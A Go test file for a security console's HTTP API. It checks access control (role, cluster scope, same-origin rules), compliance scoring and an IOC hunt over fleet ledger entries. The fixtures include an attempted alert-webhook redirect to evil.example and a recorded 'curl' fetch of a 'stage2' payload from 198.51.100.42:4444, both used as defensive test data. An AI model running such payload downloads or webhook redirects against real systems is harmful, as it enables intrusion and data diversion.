package httpapi_test

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/egeominotti/ometsuke/internal/adapter/httpapi"
	"github.com/egeominotti/ometsuke/internal/app/apptest"
	appfleet "github.com/egeominotti/ometsuke/internal/app/fleet"
	domainauth "github.com/egeominotti/ometsuke/internal/domain/auth"
	domainfleet "github.com/egeominotti/ometsuke/internal/domain/fleet"
	"github.com/egeominotti/ometsuke/internal/domain/forensics"
	"github.com/egeominotti/ometsuke/internal/domain/hardening"
	"github.com/egeominotti/ometsuke/internal/domain/ledger"
)

func TestOperatorCannotModifyAlertSettings(t *testing.T) {
	h := httpapi.New(httpapi.Deps{
		Auth: scopedStubAuth{id: domainauth.Identity{
			Subject: "op-1", Email: "op@acme.io", Role: domainauth.RoleOperator, Source: domainauth.SourceToken,
		}},
		AllowedHosts: []string{"console.acme.io"},
		Log:          discardLog(),
	})
	req := httptest.NewRequest(http.MethodPut, "https://console.acme.io/api/v1/alerts/settings",
		strings.NewReader(`{"enabled":true,"webhook_url":"https://evil.example/hook","expected_revision":"1"}`))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Origin", "https://console.acme.io")
	req.Header.Set("Sec-Fetch-Site", "same-origin")
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("PUT /api/v1/alerts/settings as operator -> %d %s, want 403", rec.Code, rec.Body.String())
	}
}

func TestMCPSecurityBlocksClusterScopedAndAllowsHTTPSAuthSameOrigin(t *testing.T) {
	mcpOK := http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"jsonrpc":"2.0","result":{}}`))
	})

	// 1. Cluster-scoped tenant MUST be forbidden from global /mcp.
	hScoped := httpapi.New(httpapi.Deps{
		Auth: scopedStubAuth{id: domainauth.Identity{
			Subject: "eu-admin", Role: domainauth.RoleAdmin, Source: domainauth.SourceToken, AllowedClusters: []string{"prod-eu"},
		}},
		AllowedHosts: []string{"console.acme.io"},
		MCP:          mcpOK,
		Log:          discardLog(),
	})
	req := httptest.NewRequest(http.MethodPost, "https://console.acme.io/mcp", strings.NewReader(`{}`))
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	hScoped.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("scoped /mcp -> %d %s, want 403", rec.Code, rec.Body.String())
	}

	// 2. Global authenticated caller over non-loopback HTTPS same-origin MUST be allowed.
	hGlobal := httpapi.New(httpapi.Deps{
		Auth: scopedStubAuth{id: domainauth.Identity{
			Subject: "global-admin", Role: domainauth.RoleAdmin, Source: domainauth.SourceOIDC,
		}},
		AllowedHosts: []string{"console.acme.io"},
		MCP:          mcpOK,
		Log:          discardLog(),
	})
	req = httptest.NewRequest(http.MethodPost, "https://console.acme.io/mcp", strings.NewReader(`{}`))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Origin", "https://console.acme.io")
	req.Header.Set("Sec-Fetch-Site", "same-origin")
	rec = httptest.NewRecorder()
	hGlobal.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("global HTTPS same-origin /mcp -> %d %s, want 200", rec.Code, rec.Body.String())
	}

	// 3. Cross-origin /mcp MUST still be refused.
	req = httptest.NewRequest(http.MethodPost, "https://console.acme.io/mcp", strings.NewReader(`{}`))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Origin", "https://evil.example")
	req.Header.Set("Sec-Fetch-Site", "cross-site")
	rec = httptest.NewRecorder()
	hGlobal.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("cross-site /mcp -> %d %s, want 403", rec.Code, rec.Body.String())
	}
}

func TestClusterScopedIsolationClosesLocalHubAndGlobalEndpoints(t *testing.T) {
	now := time.Now().UTC()
	st := &scopedAuditStore{}
	fleetSvc := appfleet.New(st, nil, time.Now)
	_, _ = fleetSvc.RecordHeartbeat(t.Context(), domainfleet.Heartbeat{NodeID: "eu-node-01", Hostname: "eu-node-01", Cluster: "prod-eu", SentAt: now})
	_, _ = fleetSvc.RecordHeartbeat(t.Context(), domainfleet.Heartbeat{NodeID: "us-node-01", Hostname: "us-node-01", Cluster: "prod-us", SentAt: now})

	eEU, _ := ledger.NewEntry(ledger.EntryFields{At: now, Node: "eu-node-01", Kind: ledger.KindExec, Process: ledger.ProcessRef{ExecID: "eu", PID: 10, Binary: "/bin/true"}})
	eUS, _ := ledger.NewEntry(ledger.EntryFields{At: now, Node: "us-node-01", Kind: ledger.KindExec, Process: ledger.ProcessRef{ExecID: "us", PID: 20, Binary: "/bin/false"}})
	viewer := &apptest.Viewer{Page: ledger.Page{Entries: []ledger.Entry{eEU, eUS}}}

	h := httpapi.New(httpapi.Deps{
		Auth: scopedStubAuth{id: domainauth.Identity{
			Subject: "eu-admin", Role: domainauth.RoleAdmin, Source: domainauth.SourceToken, AllowedClusters: []string{"prod-eu"},
		}},
		AllowedHosts:  []string{"console.acme.io"},
		FleetService:  fleetSvc,
		Enterprise:    st,
		Viewer:        viewer,
		Catalog:       govStubCatalog{},
		ExposeMetrics: true,
		Log:           discardLog(),
	})

	do := func(method, target, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, "https://console.acme.io"+target, strings.NewReader(body))
		if method != http.MethodGet {
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("Origin", "https://console.acme.io")
			req.Header.Set("Sec-Fetch-Site", "same-origin")
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	// Unscoped hub-local & global endpoints MUST return 403 for cluster-scoped callers.
	for _, tc := range []struct{ method, path, body string }{
		{http.MethodGet, "/api/v1/kernel/live", ""},
		{http.MethodGet, "/api/v1/firewall/live", ""},
		{http.MethodGet, "/api/v1/memory/processes", ""},
		{http.MethodGet, "/api/v1/memory/processes/10", ""},
		{http.MethodGet, "/api/v1/forensics/sweep", ""},
		{http.MethodGet, "/api/v1/forensics/ioc-scan", ""},
		{http.MethodGet, "/api/v1/hardening/posture", ""},
		{http.MethodGet, "/api/v1/policies", ""},
		{http.MethodGet, "/api/v1/audit", ""},
		{http.MethodGet, "/api/v1/audit/verify", ""},
		{http.MethodGet, "/api/v1/audit/worm-archive", ""},
		{http.MethodGet, "/api/v1/compliance/posture", ""},
		{http.MethodGet, "/api/v1/compliance/export", ""},
		{http.MethodGet, "/api/v1/forensics/watchlist", ""},
		{http.MethodGet, "/metrics", ""},
		{http.MethodGet, "/api/v1/entries?node=us-node-01", ""},
		{http.MethodGet, "/api/v1/stream?node=us-node-01", ""},
		{http.MethodPost, "/api/v1/actions/execute", `{"kind":"freeze-process","pid":42,"reason":"local"}`},
	} {
		rec := do(tc.method, tc.path, tc.body)
		if rec.Code != http.StatusForbidden {
			t.Errorf("%s %s -> %d (%s), want 403", tc.method, tc.path, rec.Code, rec.Body.String())
		}
	}

	// ListEntries without ?node= filters out prod-us entries.
	rec := do(http.MethodGet, "/api/v1/entries", "")
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "eu-node-01") || strings.Contains(rec.Body.String(), "us-node-01") {
		t.Fatalf("GET /api/v1/entries leaked cross-cluster entry: %d %s", rec.Code, rec.Body.String())
	}

	// Unknown GitOps pack returns 400 instead of silently exporting unrelated policies.
	rec = do(http.MethodGet, "/api/v1/gitops/export?pack=nonexistent-pack", "")
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("GET /api/v1/gitops/export unknown pack -> %d %s, want 400", rec.Code, rec.Body.String())
	}
}

func TestComplianceZeroHardeningScoreAndFleetIOCHuntUsesLedgerEntries(t *testing.T) {
	now := time.Now().UTC()
	st := &scopedAuditStore{
		fleetForen: []forensics.FleetNodeForensics{
			{NodeID: "edge-01", Hostname: "edge-01", DFIRRiskScore: 5},
		},
	}
	eIOC, _ := ledger.NewEntry(ledger.EntryFields{
		At: now, Node: "edge-01", Kind: ledger.KindKprobe, Hook: "tcp_connect",
		Args:    []string{"tcp 10.0.0.2:41111 -> 198.51.100.42:4444"},
		Process: ledger.ProcessRef{ExecID: "e-ioc", PID: 900, Binary: "/usr/bin/curl", Args: "curl http://198.51.100.42:4444/stage2"},
	})
	h := httpapi.New(httpapi.Deps{
		Enterprise: st,
		Viewer:     &apptest.Viewer{Page: ledger.Page{Entries: []ledger.Entry{eIOC}}},
		Posture: func() hardening.Report {
			return hardening.Report{
				Score:   0,
				Exposed: 1,
				Checks:  []hardening.Check{{Key: "kernel.kptr_restrict", Status: hardening.StatusExposed}},
			}
		},
		Token:    "tok-comp",
		Operator: "alice",
		Log:      discardLog(),
	})

	// 1. Hardening score 0/100 MUST NOT be promoted to default 75/100 pass.
	rec := doLoopback(h, "tok-comp", http.MethodGet, "/api/v1/compliance/posture", "")
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "0/100") || strings.Contains(rec.Body.String(), "75/100") {
		t.Fatalf("zero hardening score promoted to fallback 75: %d %s", rec.Code, rec.Body.String())
	}

	// 2. Fleet IOC hunt MUST evaluate hub ledger entries per node for IP indicators.
	rec = doLoopback(h, "tok-comp", http.MethodGet, "/api/v1/nodes/ioc-hunt?ips=198.51.100.42&builtin=false", "")
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), `"total_matches":1`) {
		t.Fatalf("fleet IOC hunt missed ledger IP IOC: %d %s", rec.Code, rec.Body.String())
	}
}
